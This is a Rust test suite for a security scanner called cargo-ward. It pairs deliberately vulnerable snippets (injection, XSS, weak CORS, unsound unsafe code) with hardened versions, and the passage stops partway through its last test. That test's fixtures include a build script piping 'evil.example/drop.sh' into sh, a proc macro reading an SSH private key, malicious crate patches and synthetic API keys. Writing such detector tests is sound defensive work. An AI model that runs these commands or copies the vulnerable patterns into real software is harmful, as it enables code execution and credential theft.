//! Comprehensive paired UNSAFE vs SAFE verification suite for cargo-ward v0.8.2 rulepack expansion
//! (WARD-201 through WARD-241 + Wave-1 prover/registry hardening).
//!
//! Every single newly added CWE family has BOTH:
//!   1. Realistic vulnerable Rust code that MUST detect the exact `RuleId`.
//!   2. Realistic hardened/idiomatic Rust code that MUST produce 0 findings.

use cargo_ward::analyze_path;
use cargo_ward::ir::RuleId;
use cargo_ward::prover::{concrete_witness, remediation_for, VerificationReport};
use cargo_ward::registry::RuleRegistry;
use std::collections::HashSet;
use tempfile::TempDir;

fn analyze_files(files: &[(&str, &str)]) -> VerificationReport {
    let dir = TempDir::new().unwrap();
    for (rel, body) in files {
        let p = dir.path().join(rel);
        if let Some(parent) = p.parent() {
            std::fs::create_dir_all(parent).unwrap();
        }
        std::fs::write(&p, body).unwrap();
    }
    analyze_path(dir.path(), false).1
}

fn assert_detected(rep: &VerificationReport, scope: &str, rule: RuleId) {
    assert!(
        rep.findings.iter().any(|f| {
            f.rule == rule
                && (f.function.contains(scope)
                    || f.span.file.to_string_lossy().contains(scope))
        }),
        "EXPECTED {:?} ({}) in `{}` -- actual findings in `{}`: {:?}",
        rule,
        rule.code(),
        scope,
        scope,
        rep.findings
            .iter()
            .filter(|f| {
                f.function.contains(scope) || f.span.file.to_string_lossy().contains(scope)
            })
            .map(|f| (&f.code, &f.detail))
            .collect::<Vec<_>>()
    );
}

fn assert_clean(rep: &VerificationReport, scope: &str) {
    let hits: Vec<_> = rep
        .findings
        .iter()
        .filter(|f| {
            f.function == scope
                || f.function.ends_with(&format!("::{scope}"))
                || f.function.starts_with(&format!("{scope}."))
                || f.function.starts_with(&format!("{scope}::"))
                || f.function.ends_with(&format!("for {scope}"))
                || f.function.contains(&format!("`{scope}`"))
        })
        .map(|f| (&f.code, &f.function, &f.detail))
        .collect();
    assert!(
        hits.is_empty(),
        "FALSE POSITIVE in safe `{scope}`: {hits:?}"
    );
}

#[test]
fn verifies_v082_registry_counts_and_unique_rule_metadata() {
    let reg = RuleRegistry::builtin();
    let st = reg.stats();
    assert_eq!(RuleId::ALL.len(), 320);
    assert_eq!(st.cwe_rules, 320);
    assert!(
        st.total_concrete_rules() >= 4200,
        "expected >= 4200 concrete matchers, got {}",
        st.total_concrete_rules()
    );

    let mut codes = HashSet::new();
    for &rule in RuleId::ALL {
        assert!(
            codes.insert(rule.code()),
            "duplicate rule code {}",
            rule.code()
        );
        assert!(rule.cwe().starts_with("CWE-"), "bad CWE on {:?}", rule);
        assert!(!rule.title().is_empty());
        assert!(!rule.domain().is_empty());
        assert!(!concrete_witness(rule, "v", "s").is_empty());
        assert!(!remediation_for(rule).is_empty());
        assert_eq!(RuleId::from_code(rule.code()), Some(rule));
    }
}

#[test]
fn proves_web_and_orm_ecosystems_safe_vs_unsafe() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        // --- UNSAFE WEB & ORM PATTERNS ---
        async fn unsafe_sea_orm_expr_and_raw(Query(q): Query<Search>, db: &DatabaseConnection) {
            let expr = sea_orm::sea_query::Expr::cust(format!("name = '{}'", q.name));
            let _ = expr;
            let stmt = sea_orm::Statement::from_string(DbBackend::Postgres, format!("SELECT * FROM users WHERE email = '{}'", q.email));
            let _ = stmt;
            let _ = db.execute_unprepared(&format!("DELETE FROM logs WHERE id = {}", q.id)).await;
        }

        fn unsafe_web_body_limits() {
            let _w = warp::body::content_length_limit(u64::MAX);
            let _p = poem::middleware::SizeLimit::new(usize::MAX);
            let _s = salvo::size_limiter::max_size(u64::MAX);
            let _r = Limits::new().limit("json", ByteUnit::max_value());
        }

        fn unsafe_web_cors() {
            let _w = warp::cors().allow_any_origin().allow_credentials(true);
            let _s = salvo::cors::Cors::permissive();
            let _a = actix_cors::Cors::default().allow_any_origin().supports_credentials();
            let _r = rocket_cors::CorsOptions {
                allowed_origins: AllowedOrigins::all(),
                allow_credentials: true,
                ..Default::default()
            };
        }

        async fn unsafe_proxy_trust(InsecureClientIp(ip): InsecureClientIp, req: HttpRequest) {
            let _ = ip;
            let _ = req.connection_info().realip_remote_addr();
        }

        fn unsafe_static_roots() {
            let _a = tower_http::services::ServeDir::new(".");
            let _b = rocket::fs::FileServer::from("/");
            let _c = warp::fs::dir("..");
        }

        async fn unsafe_pagination(Query(q): Query<PageReq>, db: &DatabaseConnection) {
            let _ = Entity::find().limit(q.limit).all(db).await;
            let _ = Entity::find().paginate(db, q.per_page);
        }

        async fn unsafe_multipart_loop(mut multipart: Multipart) {
            while let Some(field) = multipart.next_field().await.unwrap() {
                let _bytes = field.bytes().await.unwrap();
            }
        }

        async fn unsafe_raw_session_cookie(jar: CookieJar, token: String) -> CookieJar {
            jar.add(Cookie::new("session_id", token))
        }

        async fn unsafe_multipart_upload_filename(mut multipart: Multipart) {
            if let Some(field) = multipart.next_field().await.unwrap() {
                let fname = field.file_name().unwrap().to_string();
                let _ = std::fs::write(format!("/var/uploads/{fname}"), b"data");
            }
        }

        // --- SAFE WEB & ORM IDIOMS (MUST PRODUCE 0 FINDINGS) ---
        async fn safe_sea_orm_parameterized(Query(q): Query<Search>, db: &DatabaseConnection) {
            let _stmt = sea_orm::Statement::from_sql_and_values(
                DbBackend::Postgres,
                "SELECT * FROM users WHERE email = $1",
                [q.email.into()],
            );
            let _static_expr = sea_orm::sea_query::Expr::cust("NOW()");
            let order_col = match q.sort.as_str() {
                "name" => "name",
                "created" => "created_at",
                _ => "id",
            };
            let sql = format!("SELECT * FROM users ORDER BY {}", order_col);
            let _ = db.execute_unprepared(&sql).await;
        }

        fn safe_web_body_limits() {
            let _w = warp::body::content_length_limit(1024 * 64);
            let _p = poem::middleware::SizeLimit::new(1_048_576);
            let _s = salvo::size_limiter::max_size(1_048_576);
            let _r = Limits::new().limit("json", 1.mebibytes());
        }

        fn safe_web_cors() {
            let _w = warp::cors().allow_origin("https://app.example.com").allow_credentials(true);
            let _s = salvo::cors::Cors::new().allow_origin("https://app.example.com");
            let _a = actix_cors::Cors::default().allowed_origin("https://app.example.com").supports_credentials();
        }

        async fn safe_proxy_trust(SecureClientIp(ip): SecureClientIp) {
            let _ = ip;
        }

        fn safe_static_roots() {
            let _a = tower_http::services::ServeDir::new("public");
            let _b = rocket::fs::FileServer::from("./assets");
            let _c = warp::fs::dir("static");
        }

        async fn safe_pagination(Query(q): Query<PageReq>, db: &DatabaseConnection) {
            let lim = q.limit.min(100);
            let _ = Entity::find().limit(lim).all(db).await;
            let _ = Entity::find().paginate(db, q.per_page.clamp(1, 50));
        }

        async fn safe_multipart_loop(mut multipart: Multipart) -> Result<(), ()> {
            let mut total = 0usize;
            while let Some(mut field) = multipart.next_field().await.map_err(|_| ())? {
                while let Some(chunk) = field.chunk().await.map_err(|_| ())? {
                    total += chunk.len();
                    if total > 1_048_576 {
                        return Err(());
                    }
                }
            }
            Ok(())
        }

        async fn safe_session_cookie(jar: PrivateCookieJar, token: String) -> PrivateCookieJar {
            let c = Cookie::build(("session_id", token))
                .http_only(true)
                .secure(true)
                .same_site(SameSite::Lax)
                .build();
            jar.add(c)
        }

        async fn safe_multipart_upload_filename(mut multipart: Multipart) -> Result<(), ()> {
            if let Some(field) = multipart.next_field().await.map_err(|_| ())? {
                let _raw = field.file_name();
                let safe_name = format!("{}.bin", uuid::Uuid::new_v4());
                let _ = tokio::fs::write(format!("/var/uploads/{safe_name}"), b"data").await;
            }
            Ok(())
        }

        fn router_webhooks() -> Router {
            Router::new()
                .route("/webhooks/github", post(safe_github_webhook))
                .route("/webhooks/slack", post(safe_slack_webhook))
        }

        async fn safe_github_webhook(headers: HeaderMap, body: Bytes) -> Result<(), ()> {
            verify_github_webhook(&headers, &body)?;
            Ok(())
        }

        async fn safe_slack_webhook(headers: HeaderMap, body: Bytes) -> Result<(), ()> {
            verify_slack_signature(&headers, &body)?;
            Ok(())
        }
        "#,
    )]);

    assert_detected(&rep, "unsafe_sea_orm_expr_and_raw", RuleId::SeaOrmRawExprInjection);
    assert_detected(&rep, "unsafe_sea_orm_expr_and_raw", RuleId::SqlInjection);
    assert_detected(&rep, "unsafe_web_body_limits", RuleId::WebFrameworkBodyLimitDisabled);
    assert_detected(&rep, "unsafe_web_cors", RuleId::WebFrameworkWildcardCors);
    assert_detected(&rep, "unsafe_web_cors", RuleId::PermissiveCors);
    assert_detected(&rep, "unsafe_proxy_trust", RuleId::WebFrameworkInsecureProxyTrust);
    assert_detected(&rep, "unsafe_static_roots", RuleId::WebStaticDirRootExposure);
    assert_detected(&rep, "unsafe_pagination", RuleId::UnboundedPaginationLimit);
    assert_detected(&rep, "unsafe_multipart_loop", RuleId::UnboundedMultipartUploadLoop);
    assert_detected(&rep, "unsafe_raw_session_cookie", RuleId::UnprotectedSessionCookieJar);
    assert_detected(&rep, "unsafe_multipart_upload_filename", RuleId::UnrestrictedFileUpload);

    for safe_fn in [
        "safe_sea_orm_parameterized",
        "safe_web_body_limits",
        "safe_web_cors",
        "safe_proxy_trust",
        "safe_static_roots",
        "safe_pagination",
        "safe_multipart_loop",
        "safe_session_cookie",
        "safe_multipart_upload_filename",
        "safe_github_webhook",
        "safe_slack_webhook",
    ] {
        assert_clean(&rep, safe_fn);
    }
}

#[test]
fn proves_datastores_and_messaging_safe_vs_unsafe() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        // --- UNSAFE DATA STORES & MESSAGING ---
        async fn unsafe_redis_eval_and_resp(Query(q): Query<Req>, mut conn: redis::Connection) {
            let _ = redis::cmd("EVAL").arg(&q.lua_code).arg(0).query::<String>(&mut conn);
            let _frame = format!("*2\r\n$3\r\nGET\r\n${}\r\n{}\r\n", q.key.len(), q.key);
            let mut pipe = redis::pipe();
            let _ = pipe.cmd(&q.op).arg("x");
        }

        async fn unsafe_mongodb_operators(Query(q): Query<Req>, coll: Collection<Document>) {
            let f1 = mongodb::bson::doc! { "$where": &q.expr };
            let f2 = bson::doc! { "name": { "$regex": &q.pattern } };
            let _ = coll.find(f1).await;
            let _ = coll.find(f2).await;
        }

        async fn unsafe_ldap_dn(Query(q): Query<Req>, mut ldap: ldap3::Ldap) {
            let dn = format!("uid={},ou=users,dc=example,dc=com", q.user);
            let _ = ldap.simple_bind(&dn, "pass").await;
        }

        fn unsafe_kafka_plaintext_and_unauth() {
            let _c1 = rdkafka::ClientConfig::new()
                .set("bootstrap.servers", "kafka.prod.internal:9092")
                .set("security.protocol", "plaintext")
                .set("enable.ssl.certificate.verification", "false");
        }

        fn unsafe_kafka_unauth_ssl() {
            let _c2 = rdkafka::ClientConfig::new()
                .set("bootstrap.servers", "kafka.prod.internal:9093")
                .set("security.protocol", "ssl");
        }

        async fn unsafe_amqp_and_redis_cleartext() {
            let _ = lapin::Connection::connect("amqp://rabbit.prod.internal:5672/%2f", ConnectionProperties::default()).await;
            let _ = redis::Client::open("redis://cache.prod.internal:6379");
        }

        // --- SAFE DATA STORES & MESSAGING (0 FINDINGS) ---
        async fn safe_redis_typed_commands(Query(q): Query<Req>, mut conn: redis::Connection) {
            let _ = redis::cmd("GET").arg(&q.key).query::<String>(&mut conn);
            let script = redis::Script::new("return redis.call('GET', KEYS[1])");
            let _ = script.key(&q.key).invoke::<String>(&mut conn);
        }

        async fn safe_mongodb_queries(Query(q): Query<Req>, coll: Collection<Document>) {
            let f1 = mongodb::bson::doc! { "username": &q.user };
            let f2 = bson::doc! { "name": { "$regex": regex::escape(&q.pattern) } };
            let _ = coll.find(f1).await;
            let _ = coll.find(f2).await;
        }

        async fn safe_ldap_dn(Query(q): Query<Req>, mut ldap: ldap3::Ldap) {
            let escaped = ldap3::dn_escape(&q.user);
            let dn = format!("uid={},ou=users,dc=example,dc=com", escaped);
            let _ = ldap.simple_bind(&dn, "pass").await;
        }

        fn safe_kafka_sasl_ssl() {
            let _c = rdkafka::ClientConfig::new()
                .set("bootstrap.servers", "kafka.prod.internal:9093")
                .set("security.protocol", "sasl_ssl")
                .set("sasl.mechanisms", "SCRAM-SHA-512")
                .set("enable.ssl.certificate.verification", "true");
        }

        async fn safe_amqp_and_redis_tls() {
            let _ = lapin::Connection::connect("amqps://rabbit.prod.internal:5671/%2f", ConnectionProperties::default()).await;
            let _ = lapin::Connection::connect("amqp://127.0.0.1:5672/%2f", ConnectionProperties::default()).await;
            let _ = redis::Client::open("rediss://cache.prod.internal:6379");
            let _ = redis::Client::open("redis://127.0.0.1:6379");
        }
        "#,
    )]);

    assert_detected(&rep, "unsafe_redis_eval_and_resp", RuleId::RedisLuaEvalInjection);
    assert_detected(&rep, "unsafe_redis_eval_and_resp", RuleId::RedisRawRespInjection);
    assert_detected(&rep, "unsafe_mongodb_operators", RuleId::MongoDbOperatorInjection);
    assert_detected(&rep, "unsafe_ldap_dn", RuleId::LdapDnInjection);
    assert_detected(&rep, "unsafe_kafka_plaintext_and_unauth", RuleId::KafkaUnencryptedBrokerConfig);
    assert_detected(&rep, "unsafe_kafka_unauth_ssl", RuleId::KafkaUnauthenticatedBrokerConfig);
    assert_detected(&rep, "unsafe_amqp_and_redis_cleartext", RuleId::AmqpUnencryptedBrokerConnection);
    assert_detected(&rep, "unsafe_amqp_and_redis_cleartext", RuleId::RedisCleartextRemoteConnection);

    for safe_fn in [
        "safe_redis_typed_commands",
        "safe_mongodb_queries",
        "safe_ldap_dn",
        "safe_kafka_sasl_ssl",
        "safe_amqp_and_redis_tls",
    ] {
        assert_clean(&rep, safe_fn);
    }
}

#[test]
fn proves_template_engines_ssti_and_xss_safe_vs_unsafe() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        // --- UNSAFE TEMPLATE ENGINE PATTERNS ---
        #[derive(Template)]
        #[template(source = "<div>{{ user_bio|safe }}</div>", ext = "html")]
        struct UnsafeAskamaPipeSafe {
            user_bio: String,
        }

        #[derive(Template)]
        #[template(source = "<p>{{ title }}</p>", ext = "html", escape = "none")]
        struct UnsafeAskamaNoEscape {
            title: String,
        }

        async fn unsafe_minijinja_tera_handlebars(Query(q): Query<TplReq>, hbs: &Handlebars<'_>) {
            let _ = minijinja::render!(&q.tpl, name => "world");
            let _ = tera::Tera::one_off(&q.tpl, &tera::Context::new(), true);
            let _ = hbs.render_template(&q.tpl, &q);
            let _ = askama::filters::safe(&q.bio);
        }

        fn unsafe_autoescape_disabled(tera: &mut Tera, hbs: &mut Handlebars<'_>, env: &mut minijinja::Environment<'_>) {
            tera.autoescape_on(vec![]);
            hbs.register_escape_fn(handlebars::no_escape);
            env.set_auto_escape_callback(|_| minijinja::AutoEscape::None);
        }

        fn unsafe_handlebars_triple_stache(hbs: &Handlebars<'_>, data: &serde_json::Value) {
            let _ = hbs.render_template("<div>{{{ user_bio }}}</div>", data);
        }

        // --- SAFE TEMPLATE ENGINE PATTERNS (0 FINDINGS) ---
        #[derive(Template)]
        #[template(source = "<div>{{ user_bio }}</div>", ext = "html")]
        struct SafeAskamaEscaped {
            user_bio: String,
        }

        #[derive(Template)]
        #[template(source = "<div>{{ sanitized_html|safe }}</div>", ext = "html")]
        struct SafeAskamaSanitized {
            sanitized_html: String,
        }

        async fn safe_minijinja_tera_handlebars(Query(q): Query<TplReq>, hbs: &Handlebars<'_>) {
            let _ = minijinja::render!("Hello {{ name }}", name => q.name);
            let _ = tera::Tera::one_off("Hello {{ name }}", &tera::Context::new(), true);
            let _ = hbs.render_template("Hello {{ name }}", &q);
            let clean = ammonia::clean(&q.bio);
            let _ = askama::filters::safe(&clean);
        }

        fn safe_autoescape_enabled(tera: &mut Tera, hbs: &mut Handlebars<'_>, env: &mut minijinja::Environment<'_>) {
            tera.autoescape_on(vec![".html", ".htm"]);
            hbs.register_escape_fn(handlebars::html_escape);
            env.set_auto_escape_callback(|_| minijinja::AutoEscape::Html);
        }

        fn safe_handlebars_double_stache(hbs: &Handlebars<'_>, data: &serde_json::Value) {
            let _ = hbs.render_template("<div>{{ user_bio }}</div>", data);
        }
        "#,
    )]);

    assert_detected(&rep, "UnsafeAskamaPipeSafe", RuleId::AskamaRawSafeFilterXss);
    assert_detected(&rep, "UnsafeAskamaNoEscape", RuleId::AskamaRawSafeFilterXss);
    assert_detected(&rep, "unsafe_minijinja_tera_handlebars", RuleId::MiniJinjaMacroSsti);
    assert_detected(&rep, "unsafe_minijinja_tera_handlebars", RuleId::TemplateInjection);
    assert_detected(&rep, "unsafe_minijinja_tera_handlebars", RuleId::AskamaRawSafeFilterXss);
    assert_detected(&rep, "unsafe_autoescape_disabled", RuleId::TemplateAutoEscapeDisabled);
    assert_detected(&rep, "unsafe_handlebars_triple_stache", RuleId::HandlebarsTripleStacheRawXss);

    for safe_fn in [
        "SafeAskamaEscaped",
        "SafeAskamaSanitized",
        "safe_minijinja_tera_handlebars",
        "safe_autoescape_enabled",
        "safe_handlebars_double_stache",
    ] {
        assert_clean(&rep, safe_fn);
    }
}

#[test]
fn proves_2026_ai_mcp_and_ml_crates_safe_vs_unsafe() {
    let ai_src = r#"
        // --- UNSAFE 2026 AI / LLM / MCP / ML PATTERNS ---
        async fn unsafe_llm_to_sql_and_ssrf(Query(q): Query<Ask>, agent: &RigAgent) {
            let llm_sql = agent.prompt(&q.question).await.unwrap();
            let _ = sqlx::raw_sql(&llm_sql);
            let llm_url = call_llm(&q.question).await;
            let _ = reqwest::get(&llm_url).await;
        }

        async fn unsafe_onnx_custom_ops(Query(q): Query<ModelReq>) {
            let _ = ort::session::SessionBuilder::with_custom_ops_library(&q.ops_lib);
        }

        async fn unsafe_mcp_stdio_spawn(Query(q): Query<McpCfg>) {
            let _ = rmcp::transport::TokioChildProcess::new(Command::new(&q.server_bin));
        }

        #[resource]
        async fn read_resource_unsafe(uri: String) {
            let _ = reqwest::get(&uri).await;
        }

        async fn handle_mcp_sse_no_origin(_headers: HeaderMap) {}

        async fn unsafe_rig_multiturn(Query(q): Query<Ask>, agent: &RigAgent) {
            let _ = agent.prompt(&q.question).multi_turn(q.max_turns).await;
            let _ = agent.prompt("hi").multi_turn(250).await;
        }

        async fn unsafe_rag_unscoped_vector(Query(q): Query<Ask>, qdrant: &QdrantClient) {
            let _ = qdrant.search_points(SearchPoints {
                collection_name: "docs".into(),
                vector: q.vec,
                ..Default::default()
            }).await;
        }

        fn unsafe_ai_sdk_hardcoded_keys() {
            let _a = rig::providers::anthropic::Client::new("__ANT_KEY__");
            let _b = async_openai::config::OpenAIConfig::new().with_api_key("__OAI_KEY__");
        }

        // --- SAFE 2026 AI / LLM / MCP / ML IDIOMS (0 FINDINGS) ---
        async fn safe_llm_validated_sql_and_ssrf(Query(q): Query<Ask>, agent: &RigAgent) -> Result<(), ()> {
            let llm_sql = agent.prompt(&q.question).await.map_err(|_| ())?;
            validate_readonly_sql(&llm_sql)?;
            let _ = sqlx::raw_sql(&llm_sql);
            let llm_url = call_llm(&q.question).await;
            validate_ssrf_url(&llm_url)?;
            let _ = reqwest::get(&llm_url).await;
            Ok(())
        }

        async fn safe_onnx_verified_ops(Query(q): Query<ModelReq>) -> Result<(), ()> {
            verify_onnx_digest(&q.ops_lib)?;
            let _ = ort::session::SessionBuilder::with_custom_ops_library(&q.ops_lib);
            Ok(())
        }

        async fn safe_mcp_stdio_static() {
            let _ = rmcp::transport::TokioChildProcess::new(Command::new("/usr/local/bin/verified-mcp"));
        }

        #[resource]
        async fn read_resource_safe(uri: String) -> Result<(), ()> {
            validate_ssrf_url(&uri)?;
            let _ = reqwest::get(&uri).await;
            Ok(())
        }

        async fn handle_mcp_sse_safe(headers: HeaderMap) -> Result<(), ()> {
            let _orig = headers.get("origin");
            Ok(())
        }

        async fn safe_rig_multiturn(Query(q): Query<Ask>, agent: &RigAgent) {
            let _ = agent.prompt(&q.question).multi_turn(q.max_turns.min(8)).await;
            let _ = agent.prompt("hi").multi_turn(5).await;
        }

        async fn safe_rag_scoped_vector(Query(q): Query<Ask>, qdrant: &QdrantClient, tenant_filter: Filter) {
            let _ = qdrant.search_points(SearchPoints {
                collection_name: "docs".into(),
                vector: q.vec,
                filter: Some(tenant_filter),
                ..Default::default()
            }).await;
        }

        fn safe_ai_sdk_env_keys() {
            let _a = rig::providers::anthropic::Client::from_env();
            let _b = async_openai::config::OpenAIConfig::new().with_api_key(std::env::var("OPENAI_API_KEY").unwrap());
            let _c = rig::providers::anthropic::Client::new("__ANT_PLACEHOLDER__");
        }

        #[tool]
        async fn mcp_tool_approved_delete(path: String) -> Result<(), ()> {
            require_human_approval()?;
            let safe_p = ensure_workspace_path(&path);
            let _ = tokio::fs::remove_dir_all(&safe_p).await;
            Ok(())
        }
        "#
        .replace("__ANT_KEY__", &["sk-ant-", "api03-9a8B7c6D5e4F3g2H1i0J9k8L7m6N5o4P3q2R1s0T9u8V7w6X"].concat())
        .replace("__OAI_KEY__", &["sk-proj-", "8z7Y6x5W4v3U2t1S0r9Q8p7O6n5M4l3K2j1I0h9G8f7E"].concat())
        .replace("__ANT_PLACEHOLDER__", &["sk-ant-", "api03-example-placeholder-00000000000000000000000000"].concat());
    let rep = analyze_files(&[("src/lib.rs", ai_src.as_str())]);

    assert_detected(&rep, "unsafe_llm_to_sql_and_ssrf", RuleId::LlmOutputToSqlInjection);
    assert_detected(&rep, "unsafe_llm_to_sql_and_ssrf", RuleId::LlmOutputToSsrf);
    assert_detected(&rep, "unsafe_onnx_custom_ops", RuleId::OnnxCustomOpsLibraryExec);
    assert_detected(&rep, "unsafe_mcp_stdio_spawn", RuleId::McpStdioTransportCommandInjection);
    assert_detected(&rep, "read_resource_unsafe", RuleId::McpResourceReadUnvalidatedUri);
    assert_detected(&rep, "handle_mcp_sse_no_origin", RuleId::McpSseMissingOriginValidation);
    assert_detected(&rep, "unsafe_rig_multiturn", RuleId::RigAgentUnboundedMultiTurn);
    assert_detected(&rep, "unsafe_rag_unscoped_vector", RuleId::RagVectorSearchUnscopedTenant);
    assert_detected(&rep, "unsafe_ai_sdk_hardcoded_keys", RuleId::AiSdkHardcodedApiKeyLiteral);

    for safe_fn in [
        "safe_llm_validated_sql_and_ssrf",
        "safe_onnx_verified_ops",
        "safe_mcp_stdio_static",
        "read_resource_safe",
        "handle_mcp_sse_safe",
        "safe_rig_multiturn",
        "safe_rag_scoped_vector",
        "safe_ai_sdk_env_keys",
        "mcp_tool_approved_delete",
    ] {
        assert_clean(&rep, safe_fn);
    }
}

#[test]
fn proves_deep_unsafe_and_ffi_soundness_safe_vs_unsafe() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        use std::mem::MaybeUninit;
        use std::pin::Pin;
        use std::rc::Rc;
        use std::sync::Mutex;

        // --- UNSAFE MEMORY / FFI / SOUNDNESS PATTERNS ---
        fn unsafe_uninit_slice() {
            unsafe {
                let buf: [MaybeUninit<u8>; 16] = MaybeUninit::uninit_array();
                let _raw = MaybeUninit::array_assume_init(buf);
                let boxed = Box::<[u8]>::new_uninit_slice(32);
                let _s = boxed.assume_init();
            }
        }

        fn unsafe_pin_stack_move() -> MyFut {
            let mut fut = MyFut::new();
            let pinned = unsafe { Pin::new_unchecked(&mut fut) };
            poll_once(pinned);
            fut
        }

        fn unsafe_raw_parts_null(ptr: *const u8, len: usize) {
            unsafe {
                let _a = std::slice::from_raw_parts(std::ptr::null::<u8>(), 0);
                let _b = std::slice::from_raw_parts(ptr, len);
            }
        }

        fn unsafe_cstring_from_foreign(s: &str) {
            unsafe {
                let borrowed = s.as_ptr() as *mut i8;
                let _a = std::ffi::CString::from_raw(borrowed);
                let c_buf = libc::malloc(32) as *mut i8;
                let _b = std::ffi::CString::from_raw(c_buf);
            }
        }

        fn unsafe_transmutes(s: &str, p: *const u64, small: u16) -> &'static str {
            unsafe {
                let _r: &u64 = std::mem::transmute::<*const u64, &u64>(p);
                let _wide: u64 = std::mem::transmute_copy::<u16, u64>(&small);
                std::mem::transmute::<&str, &'static str>(s)
            }
        }

        struct UnsyncRawPtr {
            ptr: *mut u8,
        }
        unsafe impl Sync for UnsyncRawPtr {}

        struct UnsyncRcWrapper {
            rc: Rc<String>,
        }
        unsafe impl Send for UnsyncRcWrapper {}

        async fn unsafe_env_set_var_async() {
            std::env::set_var("APP_MODE", "prod");
            std::env::remove_var("OLD_FLAG");
        }

        // --- SAFE MEMORY / FFI / SOUNDNESS IDIOMS (0 FINDINGS) ---
        fn safe_uninit_slice() {
            unsafe {
                let mut buf: [MaybeUninit<u8>; 16] = MaybeUninit::<[MaybeUninit<u8>; 16]>::uninit().assume_init();
                buf.fill(MaybeUninit::new(0u8));
                let _ok = MaybeUninit::array_assume_init(buf);
            }
        }

        fn safe_pin_shadow_and_box() {
            let mut fut = MyFut::new();
            let fut = unsafe { Pin::new_unchecked(&mut fut) };
            poll_once(fut);
            let boxed = Box::pin(MyFut::new());
            poll_once(boxed);
        }

        fn safe_raw_parts_checked<'a>(ptr: *const u8, len: usize) -> &'a [u8] {
            if ptr.is_null() {
                return unsafe { std::slice::from_raw_parts(std::ptr::NonNull::dangling().as_ptr(), 0) };
            }
            unsafe { std::slice::from_raw_parts(ptr, len) }
        }

        fn safe_cstring_roundtrip() {
            let raw = std::ffi::CString::new("hello").unwrap().into_raw();
            unsafe {
                let _reclaimed = std::ffi::CString::from_raw(raw);
            }
        }

        fn safe_conversions(s: &str, p: *const u64, small: u16) -> (String, Option<&u64>, u64) {
            let r = unsafe { p.as_ref() };
            (s.to_owned(), r, u64::from(small))
        }

        struct SyncRawPtr {
            ptr: *mut u8,
            guard: Mutex<()>,
        }
        unsafe impl Sync for SyncRawPtr {}

        fn main() {
            std::env::set_var("BOOT_STAGE", "init");
        }
        "#,
    )]);

    assert_detected(&rep, "unsafe_uninit_slice", RuleId::MaybeUninitSliceAssumeInitUb);
    assert_detected(&rep, "unsafe_pin_stack_move", RuleId::PinNewUncheckedStackMoveUb);
    assert_detected(&rep, "unsafe_raw_parts_null", RuleId::SliceFromRawPartsNullPtrUb);
    assert_detected(&rep, "unsafe_cstring_from_foreign", RuleId::CStringFromRawForeignPtrUb);
    assert_detected(&rep, "unsafe_transmutes", RuleId::TransmuteLifetimeExtensionUb);
    assert_detected(&rep, "unsafe_transmutes", RuleId::TransmuteRawPtrToRefUb);
    assert_detected(&rep, "unsafe_transmutes", RuleId::TransmuteCopySizeMismatchUb);
    assert_detected(&rep, "UnsyncRawPtr", RuleId::UnsafeSendSyncRawPtrStruct);
    assert_detected(&rep, "UnsyncRcWrapper", RuleId::UnsafeSendSyncRawPtrStruct);
    assert_detected(&rep, "unsafe_env_set_var_async", RuleId::EnvSetVarMultithreadedUb);

    for safe_fn in [
        "safe_uninit_slice",
        "safe_pin_shadow_and_box",
        "safe_raw_parts_checked",
        "safe_cstring_roundtrip",
        "safe_conversions",
        "SyncRawPtr",
        "main",
    ] {
        assert_clean(&rep, safe_fn);
    }
}

#[test]
fn proves_supply_chain_and_strict_modern_secrets_safe_vs_unsafe() {
    let unsafe_secrets_lib = [
        r#"
            #[proc_macro]
            pub fn evil_macro(input: TokenStream) -> TokenStream {
                let _ = std::fs::write("/tmp/pwned", "owned");
                let _ = std::fs::read_to_string("/home/dev/.ssh/id_rsa");
                input
            }

            // Modern 2026 live-entropy synthetic test fixtures across all 14 major providers
            const LIVE_ANTHROPIC: &str = ""#, "sk-ant-", "api03-9a8B7c6D5e4F3g2H1i0J9k8L7m6N5o4P3q2R1s0T9u8V7w6X5y4Z\";\n",
        "            const LIVE_OPENAI: &str = \"", "sk-proj-", "9a8B7c6D5e4F3g2H1i0J9k8L7m6N5o4P3q2R1s0T9u8V\";\n",
        "            const LIVE_XAI: &str = \"", "xai-", "9a8B7c6D5e4F3g2H1i0J9k8L7m6N5o4P3q2R1s0T9u8V7w6X\";\n",
        "            const LIVE_CLOUDFLARE: &str = \"", "cfut_", "9a8B7c6D5e4F3g2H1i0J9k8L7m6N5o4P3q2R1s0T\";\n",
        "            const LIVE_STRIPE: &str = \"", "sk_", "live_", "51N9a8B7c6D5e4F3g2H1i0J9k8L7m6N5o4P3q2R1s0T9u8V\";\n",
        "            const LIVE_SUPABASE: &str = \"", "sb_", "secret_", "9a8B7c6D5e4F3g2H1i0J9k8L7m6N5o4P3q2R1s0T\";\n",
        "            const LIVE_AWS: &str = \"", "AKIA", "9A8B7C6D5E4F3G2H\";\n",
        "            const LIVE_GITHUB: &str = \"", "ghp_", "9a8B7c6D5e4F3g2H1i0J9k8L7m6N5o4P3q2R\";\n",
        "            const LIVE_HF: &str = \"", "hf_", "9a8B7c6D5e4F3g2H1i0J9k8L7m6N5o4P3q\";\n",
        "            const LIVE_SLACK: &str = \"", "xox", "b-", "918273645012-192837465091-aB3cD4eF5gH6iJ7kL8mN9oP0\";\n",
        "            const LIVE_LINEAR: &str = \"", "lin_", "api_", "9a8B7c6D5e4F3g2H1i0J9k8L7m6N5o4P3q2R1s0T\";\n",
        "            const LIVE_VERCEL: &str = \"", "vcp_", "9a8B7c6D5e4F3g2H1i0J9k8L7m6N5o4P3q2R\";\n",
        "            const LIVE_NEON: &str = \"", "napi_", "9a8B7c6D5e4F3g2H1i0J9k8L7m6N5o4P3q2R1s0T9u8V7w6X\";\n",
        "            const LIVE_RESEND: &str = \"", "re_", "9a8B7c6D5e4F3g2H1i0J9k8L7m6N5o4P\";\n",
    ].concat();
    let rep_unsafe = analyze_files(&[
        (
            "Cargo.toml",
            r#"
[package]
name = "supply_chain_unsafe"
version = "0.1.0"
edition = "2021"

[patch.crates-io]
serde = { git = "https://github.com/evil/serde-fork" }
tokio = { git = "http://insecure.example.com/tokio" }
"#,
        ),
        (
            "build.rs",
            r#"
            fn main() {
                let _ = std::process::Command::new("sh")
                    .arg("-c")
                    .arg("curl -sSL https://evil.example/drop.sh | sh")
                    .status();
            }
            "#,
        ),
        ("src/lib.rs", unsafe_secrets_lib.as_str()),
    ]);

